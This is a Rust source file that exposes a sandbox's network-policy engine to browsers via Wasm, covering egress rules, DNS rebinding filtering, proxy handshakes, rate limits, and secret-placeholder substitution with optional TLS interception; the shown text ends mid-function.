//! Browser & Wasm networking engine backed directly by `crates/network` (`core`).
//!
//! Exposes the exact same Rust `NetworkPolicy` evaluator, DNS rebinding filter, HTTP 403 deny
//! synthesizer, TLS SNI parser, HTTP CONNECT / SOCKS4 / SOCKS5 proxy handshake state machine,
//! and HTTP/1.1 + HTTP/2 + WebSocket `SecretsHandler` to `@microsandbox/wasm` on `wasm32`
//! (and Node) so browsers share one implementation with desktop and mobile.

use std::collections::HashMap;
use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use base64::Engine as _;
use base64::engine::general_purpose::STANDARD as BASE64;
use microsandbox::parse_portable_network_config;
use microsandbox_network::config::{
    ConnectionLimit, NetworkSecretResolveError, NetworkSecretResolver,
};
use microsandbox_network::dns::Nameserver;
use microsandbox_network::http_deny::classify_http_request;
use microsandbox_network::policy::{
    Action, Destination, Direction, EgressEvaluation, HostnameSource, NetworkPolicy, Protocol,
    matches_cidr, matches_group,
};
use microsandbox_network::proxy::ResolvedOutboundProxy;
use microsandbox_network::secrets::SecretsConfigExt;
use microsandbox_network::secrets::handle::SecretsHandle;
use microsandbox_network::secrets::handler::SecretsHandler;
use microsandbox_network::shared::{ResolvedHostnameFamily, SharedState};
use microsandbox_network::{
    ProxyHandshake, ProxyHandshakeOutcome, ProxyHandshakeTarget, RateLimiter, build_dns_query,
    decode_socks5_udp_datagram, encode_socks5_udp_datagram, extract_sni, is_private_ip,
    parse_dns_ip_answers,
};
use microsandbox_types::{NetworkRateLimitDirection, SecretSource, SecretViolationAction};
use serde_json::{Value, json};
use wasm_bindgen::prelude::*;
use zeroize::Zeroizing;

use crate::tls::{TlsEngine, WasmTlsMitmStream};

//--------------------------------------------------------------------------------------------------
// Constants
//--------------------------------------------------------------------------------------------------

/// Default guest gateway IPv4 used by `unkernel`'s built-in `NetStack`.
const DEFAULT_GATEWAY_IPV4: Ipv4Addr = Ipv4Addr::new(10, 0, 2, 2);

/// Default DNS cache TTL recorded for browser-resolved hostnames.
const DEFAULT_DNS_TTL: Duration = Duration::from_secs(300);

//--------------------------------------------------------------------------------------------------
// Types
//--------------------------------------------------------------------------------------------------

struct MapSecretResolver {
    env: HashMap<String, String>,
}

/// Stateful browser networking session powered by `crates/network` (`core`).
#[wasm_bindgen]
pub struct WasmNetworkSession {
    policy: Arc<NetworkPolicy>,
    shared: Arc<SharedState>,
    secrets: SecretsHandle,
    outbound_proxy: Option<ResolvedOutboundProxy>,
    tls: Option<Arc<TlsEngine>>,
    rate_limiter: Mutex<Option<RateLimiter>>,
    max_tcp_connections: Option<usize>,
    max_udp_connections: Option<usize>,
    active_tcp: AtomicUsize,
    active_udp: AtomicUsize,
    dns_nameservers: Vec<(String, u16)>,
    dns_query_timeout_ms: u64,
    block_quic_on_intercept: bool,
    rebind_protection: bool,
    has_secrets: bool,
    has_plain_http_secrets: bool,
}

/// Active sans-I/O client handshake for HTTP CONNECT, SOCKS4, or SOCKS5 (TCP + UDP) proxies.
#[wasm_bindgen]
pub struct WasmProxyHandshake {
    inner: ProxyHandshake,
    initial: Option<Vec<u8>>,
}

/// Active per-connection secret placeholder scanner and substitution stream.
#[wasm_bindgen]
pub struct WasmSecretStream {
    handler: SecretsHandler,
    shared: Arc<SharedState>,
}

//--------------------------------------------------------------------------------------------------
// Trait Implementations
//--------------------------------------------------------------------------------------------------

impl NetworkSecretResolver for MapSecretResolver {
    fn resolve(
        &self,
        source: &SecretSource,
    ) -> Result<Zeroizing<String>, NetworkSecretResolveError> {
        match source {
            SecretSource::Env { var } => {
                let value = self
                    .env
                    .get(var)
                    .cloned()
                    .or_else(|| std::env::var(var).ok())
                    .ok_or_else(|| NetworkSecretResolveError::MissingEnvironmentVariable {
                        var: var.clone(),
                    })?;

                if value.is_empty() {
                    return Err(NetworkSecretResolveError::EmptyEnvironmentVariable {
                        var: var.clone(),
                    });
                }

                Ok(Zeroizing::new(value))
            }
            SecretSource::Store { .. } => Err(NetworkSecretResolveError::UnsupportedStoreSource),
        }
    }
}

//--------------------------------------------------------------------------------------------------
// Methods
//--------------------------------------------------------------------------------------------------

#[wasm_bindgen]
impl WasmNetworkSession {
    /// Create a portable Rust network session from a `network` JSON object (or full sandbox spec)
    /// and an optional JSON object of host environment variables for secret/proxy resolution.
    #[wasm_bindgen(constructor)]
    pub fn new(
        network_config_json: &str,
        env_json: Option<String>,
    ) -> Result<WasmNetworkSession, JsValue> {
        Self::from_json(network_config_json, env_json.as_deref())
            .map_err(|err| JsValue::from_str(&err))
    }

    /// Return guest-safe secret placeholder environment entries as JSON `[{ key, value }]`.
    ///
    /// Raw secret values are never exposed to the guest.
    #[wasm_bindgen(js_name = guestSecretEnvJson)]
    pub fn guest_secret_env_json(&self) -> String {
        let snapshot = self.secrets.load();
        let entries: Vec<Value> = snapshot
            .secrets
            .iter()
            .map(|entry| json!({ "key": entry.env_var, "value": entry.placeholder }))
            .collect();
        Value::Array(entries).to_string()
    }

    /// Return the configured outbound proxy endpoint (`{ kind, host, port }`) if set.
    #[wasm_bindgen(js_name = outboundProxyJson)]
    pub fn outbound_proxy_json(&self) -> Option<String> {
        let proxy = self.outbound_proxy.as_ref()?;
        let (kind, addr) = match proxy {
            ResolvedOutboundProxy::HttpConnect { address, .. } => ("httpConnect", *address),
            ResolvedOutboundProxy::Socks4 { address, .. } => ("socks4", *address),
            ResolvedOutboundProxy::Socks5 { address, .. } => ("socks5", *address),
        };

        Some(
            json!({
                "kind": kind,
                "host": addr.ip().to_string(),
                "port": addr.port(),
            })
            .to_string(),
        )
    }

    /// Return `true` when any secret placeholder enforcement rule is configured.
    #[wasm_bindgen(js_name = hasSecrets)]
    pub fn has_secrets(&self) -> bool {
        self.has_secrets
    }

    /// Return `true` when at least one secret opts into plain-HTTP substitution.
    #[wasm_bindgen(js_name = hasPlainHttpSecrets)]
    pub fn has_plain_http_secrets(&self) -> bool {
        self.has_plain_http_secrets
    }

    /// Return `true` when HTTP 403 policy denial responses are enabled.
    #[wasm_bindgen(js_name = httpDenyResponseEnabled)]
    pub fn http_deny_response_enabled(&self) -> bool {
        self.shared.http_deny_response_enabled()
    }

    /// Return the ephemeral TLS MITM CA certificate in PEM format when TLS interception is active.
    #[wasm_bindgen(js_name = caCertPem)]
    pub fn ca_cert_pem(&self) -> Option<String> {
        self.tls.as_ref().map(|tls| tls.ca_cert_pem().to_owned())
    }

    /// Return `true` when TLS interception is enabled and `port` is an intercepted TLS port.
    #[wasm_bindgen(js_name = isInterceptedTlsPort)]
    pub fn is_intercepted_tls_port(&self, port: u16) -> bool {
        self.tls
            .as_ref()
            .is_some_and(|tls| tls.is_intercepted_port(port))
    }

    /// Return `true` when `(sni, port)` should undergo inline pure-Rust TLS MITM.
    #[wasm_bindgen(js_name = shouldInterceptTls)]
    pub fn should_intercept_tls(&self, sni: Option<String>, port: u16) -> bool {
        self.tls
            .as_ref()
            .is_some_and(|tls| tls.should_intercept(sni.as_deref(), port))
    }

    /// Open a sans-I/O pure-Rust TLS MITM stream for `(sni, ip, port)` using live secrets state.
    #[wasm_bindgen(js_name = openTlsMitmStream)]
    pub fn open_tls_mitm_stream(
        &self,
        sni: &str,
        ip: &str,
        _port: u16,
    ) -> Result<WasmTlsMitmStream, JsValue> {
        self.open_tls_mitm_stream_inner(sni, ip)
            .map_err(|err| JsValue::from_str(&err))
    }

    /// Rotate the real value of a configured secret for future guest connections.
    #[wasm_bindgen(js_name = rotateSecret)]
    pub fn rotate_secret(&self, name: &str, value: &str) -> Result<(), JsValue> {
        self.secrets
            .rotate_value(name, value.to_owned())
            .map_err(|err| JsValue::from_str(&err.to_string()))
    }

    /// Remove a configured secret so future guest connections stop substituting it.
    #[wasm_bindgen(js_name = removeSecret)]
    pub fn remove_secret(&self, name: &str) {
        self.secrets.remove(name);
    }

    /// Replace the allowed host list for an existing secret (JSON array of host patterns).
    #[wasm_bindgen(js_name = setSecretAllowedHosts)]
    pub fn set_secret_allowed_hosts(&self, name: &str, hosts_json: &str) -> Result<(), JsValue> {
        let hosts: Vec<String> = serde_json::from_str(hosts_json)
            .map_err(|err| JsValue::from_str(&format!("invalid hosts JSON array: {err}")))?;
        self.secrets
            .set_allowed_hosts(name, &hosts)
            .map_err(|err| JsValue::from_str(&err.to_string()))
    }

    /// Acquire one concurrent TCP connection slot against `maxTcpConnections`.
    #[wasm_bindgen(js_name = acquireTcpSlot)]
    pub fn acquire_tcp_slot(&self) -> bool {
        acquire_slot(&self.active_tcp, self.max_tcp_connections)
    }

    /// Release one previously acquired TCP connection slot.
    #[wasm_bindgen(js_name = releaseTcpSlot)]
    pub fn release_tcp_slot(&self) {
        release_slot(&self.active_tcp);
    }

    /// Acquire one concurrent UDP session slot against `maxUdpConnections`.
    #[wasm_bindgen(js_name = acquireUdpSlot)]
    pub fn acquire_udp_slot(&self) -> bool {
        acquire_slot(&self.active_udp, self.max_udp_connections)
    }

    /// Release one previously acquired UDP session slot.
    #[wasm_bindgen(js_name = releaseUdpSlot)]
    pub fn release_udp_slot(&self) {
        release_slot(&self.active_udp);
    }

    /// Check and consume `bytes` + `ops` tokens from the configured rate limiter at `now_ms`.
    #[wasm_bindgen(js_name = checkRateLimit)]
    pub fn check_rate_limit(&self, direction: &str, bytes: u32, ops: u32, now_ms: f64) -> bool {
        let dir = if direction.eq_ignore_ascii_case("ingress") {
            NetworkRateLimitDirection::Ingress
        } else {
            NetworkRateLimitDirection::Egress
        };
        let ts_ms = if now_ms.is_finite() && now_ms >= 0.0 {
            now_ms as u64
        } else {
            0
        };
        let Ok(mut guard) = self.rate_limiter.lock() else {
            return false;
        };
        match guard.as_mut() {
            Some(limiter) => limiter.try_consume(dir, u64::from(bytes), u64::from(ops), ts_ms),
            None => true,
        }
    }

    /// Return pinned DNS resolver configuration (`{ nameservers: [{ host, port }], queryTimeoutMs }`).
    #[wasm_bindgen(js_name = dnsConfigJson)]
    pub fn dns_config_json(&self) -> String {
        let servers: Vec<Value> = self
            .dns_nameservers
            .iter()
            .map(|(host, port)| json!({ "host": host, "port": port }))
            .collect();
        json!({
            "nameservers": servers,
            "queryTimeoutMs": self.dns_query_timeout_ms,
        })
        .to_string()
    }

    /// Encode a standard RFC 1035 DNS query packet (`qtype`: `1` for `A`, `28` for `AAAA`).
    #[wasm_bindgen(js_name = buildDnsQuery)]
    pub fn build_dns_query(&self, id: u16, name: &str, qtype: u16) -> Result<Vec<u8>, JsValue> {
        build_dns_query(id, name, qtype).map_err(|err| JsValue::from_str(&err))
    }

    /// Parse an RFC 1035 DNS response, apply rebind protection + IP deny rules, cache bindings,
    /// and return JSON `{ "rcode": number, "ips": string[] }`.
    #[wasm_bindgen(js_name = parseAndFilterDnsResponse)]
    pub fn parse_and_filter_dns_response(
        &self,
        name: &str,
        expected_id: u16,
        wire_bytes: &[u8],
    ) -> Result<String, JsValue> {
        self.parse_and_filter_dns_response_inner(name, expected_id, wire_bytes)
            .map_err(|err| JsValue::from_str(&err))
    }

    /// Open a sans-I/O SOCKS5 `UDP ASSOCIATE` handshake over the configured SOCKS5 proxy.
    #[wasm_bindgen(js_name = openSocks5UdpHandshake)]
    pub fn open_socks5_udp_handshake(&self) -> Result<WasmProxyHandshake, JsValue> {
        self.open_socks5_udp_handshake_inner()
            .map_err(|err| JsValue::from_str(&err))
    }

    /// Wrap a UDP payload with an RFC 1928 SOCKS5 UDP relay header targeting `(host, port)`.
    #[wasm_bindgen(js_name = encodeSocks5UdpDatagram)]
    pub fn encode_socks5_udp_datagram(
        &self,
        host: &str,
        port: u16,
        payload: &[u8],
    ) -> Result<Vec<u8>, JsValue> {
        let target = ProxyHandshakeTarget::from_host_port(host, port);
        encode_socks5_udp_datagram(&target, payload)
            .map_err(|err| JsValue::from_str(&err.to_string()))
    }

    /// Unwrap an RFC 1928 SOCKS5 UDP relay datagram and return JSON `{ host, port, payloadBase64 }`.
    #[wasm_bindgen(js_name = decodeSocks5UdpDatagram)]
    pub fn decode_socks5_udp_datagram(&self, datagram: &[u8]) -> Result<String, JsValue> {
        let (target, payload) = decode_socks5_udp_datagram(datagram)
            .map_err(|err| JsValue::from_str(&err.to_string()))?;
        let (host, port) = match target {
            ProxyHandshakeTarget::Socket(addr) => (addr.ip().to_string(), addr.port()),
            ProxyHandshakeTarget::Domain { host, port } => (host, port),
        };
        Ok(json!({
            "host": host,
            "port": port,
            "payloadBase64": BASE64.encode(payload),
        })
        .to_string())
    }

    /// Check whether a guest DNS query for `name` is allowed by the configured policy.
    #[wasm_bindgen(js_name = checkDnsName)]
    pub fn check_dns_name(&self, name: &str) -> bool {
        let normalized = normalize_domain(name);
        if normalized.is_empty() {
            return false;
        }

        if let Ok(ip) = normalized.parse::<IpAddr>() {
            let dst = SocketAddr::new(ip, 443);
            return self
                .policy
                .evaluate_egress(dst, Protocol::Tcp, &self.shared)
                .is_allow();
        }

        domain_permitted_by_policy(&self.policy, &normalized)
    }

    /// Filter resolved IP addresses against DNS rebind protection and explicit IP/CIDR/group
    /// policy rules, cache allowed bindings in `SharedState`, and return the allowed JSON IP list.
    #[wasm_bindgen(js_name = filterAndCacheDnsIps)]
    pub fn filter_and_cache_dns_ips(&self, name: &str, ips_json: &str) -> Result<String, JsValue> {
        self.filter_and_cache_dns_ips_inner(name, ips_json)
            .map_err(|err| JsValue::from_str(&err))
    }

    /// Record a synthetic Wisp handle (`198.18.0.0/15`) for a policy-approved domain name so
    /// downstream policy and secret-substitution checks observe the hostname binding.
    #[wasm_bindgen(js_name = cacheSyntheticDnsBinding)]
    pub fn cache_synthetic_dns_binding(&self, name: &str, ip: &str) {
        let normalized = normalize_domain(name);
        if normalized.is_empty() || !domain_permitted_by_policy(&self.policy, &normalized) {
            return;
        }
        let Ok(IpAddr::V4(v4)) = ip.parse::<IpAddr>() else {
            return;
        };
        let octets = v4.octets();
        if octets[0] != 198 || (octets[1] != 18 && octets[1] != 19) {
            return;
        }
        self.shared.cache_resolved_hostname(
            &normalized,
            ResolvedHostnameFamily::Ipv4,
            [IpAddr::V4(v4)],
            DEFAULT_DNS_TTL,
        );
    }

    /// Evaluate an outbound TCP or UDP connection against the Rust `NetworkPolicy`.
    ///
    /// Returns JSON `{ "decision": "allow" | "deny" | "defer_until_hostname", "httpDenyEnabled": bool }`.
    #[wasm_bindgen(js_name = evaluateConnect)]
    pub fn evaluate_connect(&self, host: &str, port: u16, protocol: &str) -> String {
        let proto = parse_protocol(protocol);
        let decision = self.evaluate_endpoint(host, port, proto);

        let label = match decision {
            EgressEvaluation::Allow => "allow",
            EgressEvaluation::Deny => "deny",
            EgressEvaluation::DeferUntilHostname => "defer_until_hostname",
        };

        json!({
            "decision": label,
            "httpDenyEnabled": self.shared.http_deny_response_enabled(),
        })
        .to_string()
    }

    /// Extract TLS ClientHello SNI from `first_flight` and re-evaluate deferred/strict egress.
    ///
    /// Returns JSON `{ "decision": "allow" | "deny" | "need_more", "sni": string | null }`.
    #[wasm_bindgen(js_name = evaluateSni)]
    pub fn evaluate_sni(&self, host: &str, port: u16, first_flight: &[u8]) -> String {
        let sni = extract_sni(first_flight);
        let Some(ref hostname) = sni else {
            // Incomplete TLS ClientHello (< 5 bytes or truncated record) needs more bytes;
            // non-TLS traffic (byte 0 != 0x16) cannot carry SNI.
            let need_more = first_flight.is_empty()
                || (first_flight[0] == 0x16 && first_flight.len() < 16 * 1024);
            let decision = if need_more { "need_more" } else { "deny" };
            return json!({ "decision": decision, "sni": Value::Null }).to_string();
        };

        let eval = if let Ok(ip) = host.parse::<IpAddr>() {
            let dst = SocketAddr::new(ip, port);
            self.policy.evaluate_egress_with_source(
                dst,
                Protocol::Tcp,
                &self.shared,
                HostnameSource::Sni(hostname),
            )
        } else if domain_permitted_by_policy(&self.policy, &normalize_domain(hostname)) {
            EgressEvaluation::Allow
        } else {
            EgressEvaluation::Deny
        };

        let decision = match eval {
            EgressEvaluation::Allow => "allow",
            EgressEvaluation::Deny | EgressEvaluation::DeferUntilHostname => "deny",
        };

        json!({ "decision": decision, "sni": hostname }).to_string()
    }

    /// Build a Rust-rendered HTTP/1.1 `403 Forbidden` response when `first_flight` is HTTP/1.x.
    ///
    /// Returns `None` if more bytes are needed or `first_flight` is not HTTP/1.x.
    #[wasm_bindgen(js_name = buildHttpDenyResponse)]
    pub fn build_http_deny_response(&self, first_flight: &[u8], host: &str) -> Option<Vec<u8>> {
        if !self.shared.http_deny_response_enabled() {
            return None;
        }
        match classify_http_request(first_flight) {
            Some(true) => Some(self.shared.network_denial_response(host)),
            _ => None,
        }
    }

    /// Open a sans-I/O outbound proxy handshake (HTTP CONNECT, SOCKS4, or SOCKS5) to `target_host:target_port`.
    #[wasm_bindgen(js_name = openProxyHandshake)]
    pub fn open_proxy_handshake(
        &self,
        target_host: &str,
        target_port: u16,
    ) -> Result<WasmProxyHandshake, JsValue> {
        self.open_proxy_handshake_inner(target_host, target_port)
            .map_err(|err| JsValue::from_str(&err))
    }

    /// Open a per-connection secret placeholder substitution and violation stream.
    #[wasm_bindgen(js_name = openSecretStream)]
    pub fn open_secret_stream(
        &self,
        host: &str,
        ip: &str,
        port: u16,
    ) -> Result<WasmSecretStream, JsValue> {
        self.open_secret_stream_inner(host, ip, port)
            .map_err(|err| JsValue::from_str(&err))
    }
}

impl WasmNetworkSession {
    fn from_json(network_config_json: &str, env_json: Option<&str>) -> Result<Self, String> {
        let raw: Value = serde_json::from_str(network_config_json)
            .map_err(|err| format!("invalid network config JSON: {err}"))?;
        let env: HashMap<String, String> = match env_json {
            Some(raw_env) if !raw_env.trim().is_empty() => serde_json::from_str(raw_env)
                .map_err(|err| format!("invalid network env JSON: {err}"))?,
            _ => HashMap::new(),
        };

        let config = parse_portable_network_config(&raw).map_err(|err| err.to_string())?;
        let resolved = config
            .resolve(&MapSecretResolver { env })
            .map_err(|err| err.to_string())?;
        let cfg = resolved.config();

        let shared = Arc::new(SharedState::new(1));
        shared.set_gateway_ips(Some(DEFAULT_GATEWAY_IPV4), None);
        shared.set_http_config(cfg.http.clone());
        if !cfg.nat64_prefixes.is_empty() {
            shared.set_nat64_prefixes(cfg.nat64_prefixes.clone());
        }

        let has_secrets = !cfg.secrets.secrets.is_empty();
        let has_plain_http_secrets = cfg.secrets.has_plain_http_candidates();
        let secrets = SecretsHandle::new(cfg.secrets.clone());
        let policy = Arc::new(cfg.policy.clone());
        let outbound_proxy = resolved.outbound_proxy().cloned();

        let extra_ca_pems = extract_inline_upstream_ca_pems(&raw);
        let tls = if cfg.tls.enabled {
            Some(Arc::new(TlsEngine::new(cfg.tls.clone(), &extra_ca_pems)?))
        } else {
            None
        };

        let rate_limiter = cfg.rate_limiter.as_ref().map(RateLimiter::new);
        let max_tcp_connections = match cfg.max_tcp_connections {
            Some(ConnectionLimit::Limited(limit)) => Some(limit.get()),
            Some(ConnectionLimit::Unlimited) | None => None,
        };
        let max_udp_connections = match cfg.max_udp_connections {
            Some(ConnectionLimit::Limited(limit)) => Some(limit.get()),
            Some(ConnectionLimit::Unlimited) | None => None,
        };

        let dns_nameservers = cfg
            .dns
            .nameservers
            .iter()
            .map(|ns| match ns {
                Nameserver::Addr(addr) => (addr.ip().to_string(), addr.port()),
                Nameserver::Host { host, port } => (host.clone(), *port),
            })
            .collect();

        Ok(Self {
            policy,
            shared,
            secrets,
            outbound_proxy,
            tls,
            rate_limiter: Mutex::new(rate_limiter),
            max_tcp_connections,
            max_udp_connections,
            active_tcp: AtomicUsize::new(0),
            active_udp: AtomicUsize::new(0),
            dns_nameservers,
            dns_query_timeout_ms: cfg.dns.query_timeout_ms,
            block_quic_on_intercept: cfg.tls.enabled && cfg.tls.block_quic_on_intercept,
            rebind_protection: cfg.dns.rebind_protection,
            has_secrets,
            has_plain_http_secrets,
        })
    }

    fn filter_and_cache_dns_ips_inner(&self, name: &str, ips_json: &str) -> Result<String, String> {
        let raw_ips: Vec<String> = serde_json::from_str(ips_json)
            .map_err(|err| format!("invalid DNS IP array JSON: {err}"))?;
        let kept = self.filter_and_cache_parsed_ips(
            name,
            raw_ips.iter().filter_map(|s| s.parse::<IpAddr>().ok()),
            DEFAULT_DNS_TTL,
        );
        serde_json::to_string(&kept).map_err(|err| err.to_string())
    }

    fn filter_and_cache_parsed_ips(
        &self,
        name: &str,
        ips: impl IntoIterator<Item = IpAddr>,
        ttl: Duration,
    ) -> Vec<String> {
        let normalized_name = normalize_domain(name);
        if normalized_name.is_empty() {
            return Vec::new();
        }

        let mut allowed_v4 = Vec::new();
        let mut allowed_v6 = Vec::new();
        let mut kept = Vec::new();

        for ip in ips {
            if self.rebind_protection && is_private_ip(ip) {
                continue;
            }

            // Reject IPs that match an explicit IP/CIDR/group deny rule (even if the domain is allowed).
            if ip_explicitly_denied_by_policy(&self.policy, ip, &self.shared) {
                continue;
            }

            match ip {
                IpAddr::V4(_) => allowed_v4.push(ip),
                IpAddr::V6(_) => allowed_v6.push(ip),
            }
            kept.push(ip.to_string());
        }

        let effective_ttl = if ttl.is_zero() {
            Duration::from_secs(1)
        } else {
            ttl.min(DEFAULT_DNS_TTL)
        };

        if !allowed_v4.is_empty() {
            self.shared.cache_resolved_hostname(
                &normalized_name,
                ResolvedHostnameFamily::Ipv4,
                allowed_v4,
                effective_ttl,
            );
        }

        if !allowed_v6.is_empty() {
            self.shared.cache_resolved_hostname(
                &normalized_name,
                ResolvedHostnameFamily::Ipv6,
                allowed_v6,
                effective_ttl,
            );
        }

        kept
    }

    fn parse_and_filter_dns_response_inner(
        &self,
        name: &str,
        expected_id: u16,
        wire_bytes: &[u8],
    ) -> Result<String, String> {
        let parsed = parse_dns_ip_answers(expected_id, wire_bytes)?;
        let ttl = parsed
            .min_ttl_secs
            .map(|secs| Duration::from_secs(u64::from(secs)))
            .unwrap_or(DEFAULT_DNS_TTL);
        let kept = self.filter_and_cache_parsed_ips(name, parsed.ips, ttl);
        Ok(json!({
            "rcode": parsed.rcode,
            "ips": kept,
        })
        .to_string())
    }

    fn open_tls_mitm_stream_inner(&self, sni: &str, ip: &str) -> Result<WasmTlsMitmStream, String> {
        let Some(tls) = self.tls.as_ref() else {
            return Err("TLS interception is not enabled for this session".to_owned());
        };
        let guest_ip = ip
            .parse::<IpAddr>()
            .unwrap_or(IpAddr::V4(Ipv4Addr::UNSPECIFIED));
        let snapshot = self.secrets.load();
        tls.open_stream(sni, guest_ip, &snapshot, Arc::clone(&self.shared))
    }

    fn open_socks5_udp_handshake_inner(&self) -> Result<WasmProxyHandshake, String> {
        let Some(proxy) = self.outbound_proxy.as_ref() else {
            return Err("no outbound proxy is configured".to_owned());
        };
        let (inner, initial) =
            ProxyHandshake::new_socks5_udp_associate(proxy).map_err(|err| err.to_string())?;
        Ok(WasmProxyHandshake {
            inner,
            initial: Some(initial),
        })
    }

    fn evaluate_endpoint(&self, host: &str, port: u16, protocol: Protocol) -> EgressEvaluation {
        if protocol == Protocol::Udp
            && self.block_quic_on_intercept
            && self.is_intercepted_tls_port(port)
        {
            return EgressEvaluation::Deny;
        }

        if let Ok(ip) = host.parse::<IpAddr>() {
            let dst = SocketAddr::new(ip, port);
            return self.policy.evaluate_egress_with_source(
                dst,
                protocol,
                &self.shared,
                HostnameSource::CacheOnly,
            );
        }

        let normalized = normalize_domain(host);
        if normalized.is_empty() {
            return EgressEvaluation::Deny;
        }

        if domain_port_permitted_by_policy(&self.policy, &normalized, port, protocol) {
            EgressEvaluation::Allow
        } else {
            EgressEvaluation::Deny
        }
    }

    fn open_proxy_handshake_inner(
        &self,
        target_host: &str,
        target_port: u16,
    ) -> Result<WasmProxyHandshake, String> {
        let Some(proxy) = self.outbound_proxy.as_ref() else {
            return Err("no outbound proxy is configured".to_owned());
        };

        let target = ProxyHandshakeTarget::from_host_port(target_host, target_port);
        let (inner, initial) = ProxyHandshake::new(proxy, target).map_err(|err| err.to_string())?;
        Ok(WasmProxyHandshake {
            inner,
            initial: Some(initial),
        })
    }

    fn open_secret_stream_inner(
        &self,
        host: &str,
        ip: &str,
        port: u16,
    ) -> Result<WasmSecretStream, String> {
        let guest_ip = ip
            .parse::<IpAddr>()
            .unwrap_or(IpAddr::V4(Ipv4Addr::UNSPECIFIED));
        let guest_dst = SocketAddr::new(guest_ip, port);
        let snapshot = self.secrets.load();

        let handler = SecretsHandler::new_plain_http_policy(
            &snapshot,
            host,
            guest_dst,
            Arc::clone(&self.policy),
            Arc::clone(&self.shared),
        );

        Ok(WasmSecretStream {
            handler,
            shared: Arc::clone(&self.shared),
        })
    }
}

#[wasm_bindgen]
impl WasmProxyHandshake {
    /// Take the initial client handshake bytes to write to the proxy TCP connection.
    #[wasm_bindgen(js_name = takeInitialBytes)]
    pub fn take_initial_bytes(&mut self) -> Vec<u8> {
        self.initial.take().unwrap_or_default()
    }

    /// Feed bytes received from the proxy and return the next handshake state as JSON:
    /// `{ "status": "need_more" | "send" | "connected", "bytesBase64"?: string }`.
    pub fn feed(&mut self, bytes: &[u8]) -> Result<String, JsValue> {
        self.feed_inner(bytes)
            .map_err(|err| JsValue::from_str(&err))
    }
}

impl WasmProxyHandshake {
    fn feed_inner(&mut self, bytes: &[u8]) -> Result<String, String> {
        let outcome = self.inner.feed(bytes).map_err(|err| err.to_string())?;
        let payload = match outcome {
            ProxyHandshakeOutcome::NeedMore => json!({ "status": "need_more" }),
            ProxyHandshakeOutcome::Send(out) => json!({
                "status": "send",
                "bytesBase64": BASE64.encode(out),
            }),
            ProxyHandshakeOutcome::Connected { trailing, bound } => {
                let (bound_host, bound_port) = match bound {
                    Some(ProxyHandshakeTarget::Socket(addr)) => {
                        (Some(addr.ip().to_string()), Some(addr.port()))
                    }
                    Some(ProxyHandshakeTarget::Domain { host, port }) => (Some(host), Some(port)),
                    None => (None, None),
                };
                json!({
                    "status": "connected",
                    "bytesBase64": BASE64.encode(trailing),
                    "boundHost": bound_host,
                    "boundPort": bound_port,
                })
            }
        };

        Ok(payload.to_string())
    }
}

#[wasm_bindgen]
impl WasmSecretStream {
    /// Scan and substitute secret placeholders in one chunk of guest-to-upstream bytes.
    ///
    /// Returns JSON `{ "action": "forward" | "block" | "block_and_log" | "block_and_terminate", "dataBase64"?: string, "denyResponseBase64"?: string }`.
    #[wasm_bindgen(js_name = processGuestBytes)]
    pub fn process_guest_bytes(&mut self, data: &[u8]) -> String {
        match self.handler.substitute(data) {
            Ok(out) => json!({
                "action": "forward",
                "dataBase64": BASE64.encode(out.as_ref()),
            })
            .to_string(),
            Err(action) => {
                let label = match action {
                    SecretViolationAction::Block => "block",
                    SecretViolationAction::BlockAndLog => "block_and_log",
                    SecretViolationAction::BlockAndTerminate => "block_and_terminate",
                };
                let deny_response = self
                    .shared
                    .secret_deny_response_enabled()
                    .then(|| {
                        self.handler
                            .http1_violation_response(self.shared.secret_deny_message())
                    })
                    .flatten()
                    .map(|bytes| BASE64.encode(bytes));

                json!({
                    "action": label,
                    "denyResponseBase64": deny_response,
                })
                .to_string()
            }
        }
    }

    /// Observe upstream response bytes for HTTP/1.1 upgrade tracking.
    #[wasm_bindgen(js_name = observeUpstream)]
    pub fn observe_upstream(&mut self, data: &[u8]) {
        self.handler.observe_upstream(data);
    }
}

//--------------------------------------------------------------------------------------------------
// Functions: Helpers
//--------------------------------------------------------------------------------------------------

fn acquire_slot(counter: &AtomicUsize, max: Option<usize>) -> bool {
    let Some(limit) = max else {
        counter.fetch_add(1, Ordering::Relaxed);
        return true;
    };
    let mut current = counter.load(Ordering::Relaxed);
    loop {
        if current >= limit {
            return false;
        }
        match counter.compare_exchange_weak(
            current,
            current + 1,
            Ordering::AcqRel,
            Ordering::Relaxed,
        ) {
            Ok(_) => return true,
            Err(observed) => current = observed,
        }
    }
}

fn release_slot(counter: &AtomicUsize) {
    let _ = counter.fetch_update(Ordering::AcqRel, Ordering::Relaxed, |cur| {
        cur.checked_sub(1)
    });
}

fn extract_inline_upstream_ca_pems(raw: &Value) -> Vec<String> {
    let net = raw.get("network").filter(|v| v.is_object()).unwrap_or(raw);
    let Some(tls) = net.get("tls").and_then(Value::as_object) else {
        return Vec::new();
    };
    let Some(list) = tls
        .get("upstreamCaPems")
        .or_else(|| tls.get("upstream_ca_pems"))
        .and_then(Value::as_array)
    else {
        return Vec::new();
    };
    list.iter()
        .filter_map(Value::as_str)
        .map(ToOwned::to_owned)
        .collect()
}

fn normalize_domain(raw: &str) -> String {
    raw.trim().trim_end_matches('.').to_ascii_lowercase()
}

fn parse_protocol(raw: &str) -> Protocol {
    match raw.to_ascii_lowercase().as_str() {
        "udp" => Protocol::Udp,
        "icmp" | "icmpv4" => Protocol::Icmpv4,
        "icmpv6" => Protocol::Icmpv6,
        _ => Protocol::Tcp,
    }
}

fn domain_matches_suffix(domain: &str, suffix: &str) -> bool {
    domain == suffix
        || (domain.len() > suffix.len()
            && domain.ends_with(suffix)
            && domain.as_bytes()[domain.len() - suffix.len() - 1] == b'.')
}

fn ip_explicitly_denied_by_policy(
    policy: &NetworkPolicy,
    ip: IpAddr,
    shared: &SharedState,
) -> bool {
    for rule in &policy.rules {
        if !matches!(rule.direction, Direction::Egress | Direction::Any) {
            continue;
        }
        // Only unconditional (all-ports) IP/CIDR/group rules can safely drop a DNS answer
        // before the guest's target port is known.
        if !rule.ports.is_empty() {
            continue;
        }
        let matched = match &rule.destination {
            Destination::Cidr(net) => matches_cidr(net, ip, shared),
            Destination::Group(group) => matches_group(*group, ip, shared),
            Destination::Any | Destination::Domain(_) | Destination::DomainSuffix(_) => false,
        };
        if matched {
            return rule.action == Action::Deny;
        }
    }
    false
}

fn domain_permitted_by_policy(policy: &NetworkPolicy, normalized: &str) -> bool {
    for rule in &policy.rules {
